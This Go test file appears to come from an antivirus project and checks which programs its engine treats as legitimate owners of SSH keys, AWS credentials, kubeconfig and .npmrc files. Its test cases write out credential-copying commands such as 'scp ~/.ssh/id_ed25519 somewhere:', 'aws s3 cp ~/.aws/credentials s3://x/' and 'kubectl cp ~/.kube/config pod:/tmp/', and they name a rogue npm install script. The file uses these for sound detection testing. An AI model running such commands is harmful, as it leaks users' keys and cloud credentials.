package engine

import (
	"os"
	"path/filepath"
	"runtime"
	"testing"
	"time"

	"github.com/vulnix0x4/a-better-antivirus/internal/config"
	"github.com/vulnix0x4/a-better-antivirus/internal/procinfo"
	"github.com/vulnix0x4/a-better-antivirus/internal/provenance"
)

// sysSSH is the system's own ssh on this system ("" when there's none to
// test with: a container without OpenSSH).
func sysSSH(t *testing.T) string {
	t.Helper()
	p := map[string]string{"windows": `C:\Windows\System32\OpenSSH\ssh.exe`, "darwin": "/usr/bin/ssh", "linux": "/usr/bin/ssh"}[runtime.GOOS]
	if runtime.GOOS == "linux" {
		if _, err := os.Stat(p); err != nil {
			t.Skip("no /usr/bin/ssh here")
		}
	}
	return p
}

// Re-check 2, the blocker: plain ssh (git push, scp, rsync over SSH, an
// editor's remote features, a Git GUI) reading your own SSH key was frozen
// as "Possible stealer". The system's ssh is the key's owner: quiet.
func TestSSHReadsItsOwnKeyQuietly(t *testing.T) {
	ssh := sysSSH(t)
	e, ops, _ := realLevel(t, config.RealDataStandard)
	ops.sigs[ssh] = provenance.Result{Valid: true, Signer: map[string]string{"windows": "Microsoft Windows", "darwin": "Software Signing"}[runtime.GOOS]}
	ds := devStores(t)
	e.mu.Lock()
	cls := e.classifierLocked("")
	e.mu.Unlock()
	app := anchorApp(t, cls, ops) // (round 5: whom the read is for is what started it; an installed app's git, here)
	for i, img := range []string{ssh, ssh, ssh} {
		pid := uint32(777100 + i)
		ops.images[pid] = img
		startedBy(ops, pid, app)
		e.HandleRealRead(devRead(ds["ssh"], pid, img, time.Now().Add(time.Duration(i)*time.Minute)))
		if ops.frozen(pid) || len(ops.alerts()) != 0 {
			t.Fatalf("ssh reading its key, read %d: frozen=%v %s", i+1, ops.frozen(pid), alertWords(ops.alerts()))
		}
	}
	// Nothing ABA can see above it (a scheduled job, a terminal nobody
	// typed in): not quiet, but never taken for a sender either: a look.
	const lone = 777109
	ops.images[lone] = ssh
	e.HandleRealRead(devRead(ds["ssh"], lone, ssh, time.Now().Add(time.Hour)))
	if ops.frozen(lone) {
		t.Fatalf("ssh with nothing above it: frozen (%s)", alertWords(ops.alerts()))
	}
}

// A program named ssh in a folder you can write to is anyone's: it reads
// your keys as a stranger (a sender: held at its first read).
func TestACopyOfSSHIsNotTheOwner(t *testing.T) {
	e, ops, _ := realLevel(t, config.RealDataStandard)
	u := realUser()
	img := map[string]string{"windows": u.LocalAppData + `\Temp\x\ssh.exe`, "darwin": u.Profile + "/.cache/x/ssh", "linux": u.Profile + "/.cache/x/ssh"}[runtime.GOOS]
	const pid = 777110
	ops.images[pid] = img
	e.HandleRealRead(devRead(devStores(t)["ssh"], pid, img, time.Now()))
	if !ops.frozen(pid) && len(ops.alerts()) == 0 {
		t.Fatalf("a copy of ssh in %s reading the SSH key: nothing", img)
	}
}

// Re-check 3, proved: scp and sftp were owners of the SSH keys, so `scp
// ~/.ssh/id_ed25519 somewhere:` copied the key out with no alert. Their ssh
// child opens the key to log in; scp or sftp opening it is copying it.
// And an owner asked by its ordinary arguments to hand its secret out
// (gpg --export-secret-keys, aws configure export-credentials, kubectl
// config view --raw) is no owner for that read.
func TestAnOwnerUsedToCopyOrPrintIsNoOwner(t *testing.T) {
	ssh := sysSSH(t)
	dir := ssh[:len(ssh)-len(baseName(ssh))]
	exe := map[string]string{"windows": ".exe"}[runtime.GOOS]
	e, ops, _ := realLevel(t, config.RealDataStandard)
	sig := provenance.Result{Valid: true, Signer: map[string]string{"windows": "Microsoft Windows", "darwin": "Software Signing"}[runtime.GOOS]}
	for i, name := range []string{"scp", "sftp"} {
		img := dir + name + exe
		ops.sigs[img] = sig
		pid := uint32(777200 + i)
		ops.images[pid] = img
		e.HandleRealRead(devRead(devStores(t)["ssh"], pid, img, time.Now()))
		if !ops.frozen(pid) && len(ops.alerts()) == 0 {
			t.Errorf("%s copying the SSH key: nothing", name)
		}
	}
	// Round 5: no word list. An owner that names the store's file (or its
	// folder) on its own command line is copying it, whatever words it
	// uses: no owner for that read. Told which file to USE, it is at work.
	e2, ops2, _ := realLevel(t, config.RealDataStandard)
	e2.mu.Lock()
	cls := e2.classifierLocked("")
	home := e2.cfg.User.Profile
	e2.mu.Unlock()
	sys := map[string]string{"windows": `C:\Windows\System32\`, "darwin": "/usr/bin/", "linux": "/usr/bin/"}[runtime.GOOS]
	sep := string(filepath.Separator)
	awsCreds := filepath.Join(home, ".aws", "credentials")
	kubeCfg := filepath.Join(home, ".kube", "config")
	for _, c := range []struct {
		kind, tool, cmd, path string
		owner                 bool
	}{
		{"aws", "aws", "aws s3 cp ~/.aws/credentials s3://x/", awsCreds, false},
		{"aws", "aws", "aws s3 cp " + awsCreds + " s3://x/", awsCreds, false},
		{"aws", "aws", "aws s3 sync ~ s3://x/", awsCreds, false},
		{"aws", "aws", "aws s3 cp .aws" + sep + "credentials s3://x/", awsCreds, false},
		{"aws", "aws", "aws s3 cp --sse AES256 ./credentials s3://x/", awsCreds, false},
		{"aws", "aws", "aws s3api put-object --body=" + awsCreds + " --bucket x", awsCreds, false},
		{"kube", "kubectl", "kubectl cp ~/.kube/config pod:/tmp/", kubeCfg, false},
		{"kube", "kubectl", "kubectl apply -f " + kubeCfg, kubeCfg, false},
		{"aws", "aws", "aws configure get region", awsCreds, true},
		{"aws", "aws", "aws s3 ls", awsCreds, true},
		{"kube", "kubectl", "kubectl --kubeconfig " + kubeCfg + " get pods", kubeCfg, true},
		{"kube", "kubectl", "kubectl --kubeconfig=" + kubeCfg + " get pods", kubeCfg, true},
		{"kube", "kubectl", "kubectl config view --raw", kubeCfg, true}, // (printing: whom it's for is what started it)
	} {
		pid := uint32(777300)
		e2.Ops = &devOps{realOps: ops2, cmd: map[uint32]string{pid: c.cmd}}
		img := sys + c.tool + exe
		got := e2.devOwnerOf(cls, c.kind, pid, img, sig, c.path).why
		if runtime.GOOS == "linux" && !exists(img) {
			continue
		}
		if (got != "") != c.owner {
			t.Errorf("%q reading %s: owner %q", c.cmd, c.path, got)
		}
	}
}

func exists(p string) bool { _, err := os.Stat(p); return err == nil }

// Each developer store's own tools, where the system or an administrator
// put them: their owners (devOwner); the same names elsewhere aren't.
func TestDeveloperKeyOwners(t *testing.T) {
	e, ops, _ := realLevel(t, config.RealDataStandard)
	e.mu.Lock()
	cls := e.classifierLocked("")
	e.mu.Unlock()
	sys := map[string]string{"windows": `C:\Windows\System32\`, "darwin": "/usr/bin/", "linux": "/usr/bin/"}[runtime.GOOS]
	exe := map[string]string{"windows": ".exe"}[runtime.GOOS]
	sig := provenance.Result{Valid: true, Signer: map[string]string{"windows": "Microsoft Windows", "darwin": "Software Signing"}[runtime.GOOS]}
	for kind, name := range map[string]string{"ssh": "ssh-add", "git": "git-credential-osxkeychain", "gpg": "gpg-agent", "kube": "kubectl", "docker": "docker-credential-desktop", "aws": "aws"} {
		img := sys + name + exe
		if runtime.GOOS == "linux" {
			if _, err := os.Stat(img); err != nil {
				continue // (only what this system has: Linux knows a program's place by the file)
			}
		}
		if got := e.devOwner(cls, kind, 1, img, sig); got == "" {
			t.Errorf("%s reading %s keys: not the owner", img, kind)
		}
		if got := e.devOwner(cls, "aws", 1, sys+"curl"+exe, sig); got != "" {
			t.Errorf("curl owns AWS keys: %s", got)
		}
	}
	home := realUser().Profile
	if got := e.devOwner(cls, "kube", 1, home+"/Downloads/kubectl"+exe, provenance.Result{}); got != "" {
		t.Errorf("a kubectl in Downloads owns the cluster login: %s", got)
	}
	// npm reading its own .npmrc: the package manager's store.
	// (nvm's layout; nvm-windows' on Windows: npm next to node.exe.)
	node, npmCli := home+"/.nvm/versions/node/v22/bin/node", home+"/.nvm/versions/node/v22/lib/node_modules/npm/bin/npm-cli.js"
	if runtime.GOOS == "windows" {
		node, npmCli = home+`\AppData\Roaming\nvm\v22.0.0\node.exe`, home+`\AppData\Roaming\nvm\v22.0.0\node_modules\npm\bin\npm-cli.js`
	}
	d := &devOps{realOps: ops, cmd: map[uint32]string{5: `node "` + npmCli + `" publish`,
		6: "node " + home + "/proj/node_modules/evil/install.js"}}
	e.Ops = d
	if got := e.devOwner(cls, "npm", 5, node, provenance.Result{}); got == "" {
		t.Error("npm reading .npmrc: not the owner")
	}
	if got := e.devOwner(cls, "npm", 6, node, provenance.Result{}); got != "" {
		t.Errorf("a package's install script owns .npmrc: %s", got)
	}
	_ = procinfo.Ancestor{}
}
